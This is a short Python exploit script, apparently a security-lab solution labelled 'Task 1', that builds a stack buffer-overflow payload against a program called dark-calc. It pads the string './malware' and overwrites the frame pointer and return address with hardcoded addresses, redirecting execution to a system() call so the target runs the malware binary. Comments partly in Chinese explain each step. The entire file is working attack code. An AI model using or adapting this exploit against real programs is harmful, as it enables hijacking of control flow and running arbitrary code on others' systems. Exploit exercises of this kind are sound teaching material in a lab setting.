#!/usr/bin/env python3
"""Task 1: build the payload for attack/dark-calc.

Overwrite input's return address so that eval's system() call runs ./malware.
"""
import sys
from struct import pack

cmd = b"./malware\x00"               # strcpy 进 command_buf 的字符串
frame = pack("<Q", 0x721000800ff0)   # 栈顶：让 eval 尾部的 leave/ret 能正常展开
ret = pack("<Q", 0x401a6b)           # eval 中 mov edi,0x6030d0; call system

payload = cmd.ljust(16, b"A") + frame + ret
sys.stdout.buffer.write(payload)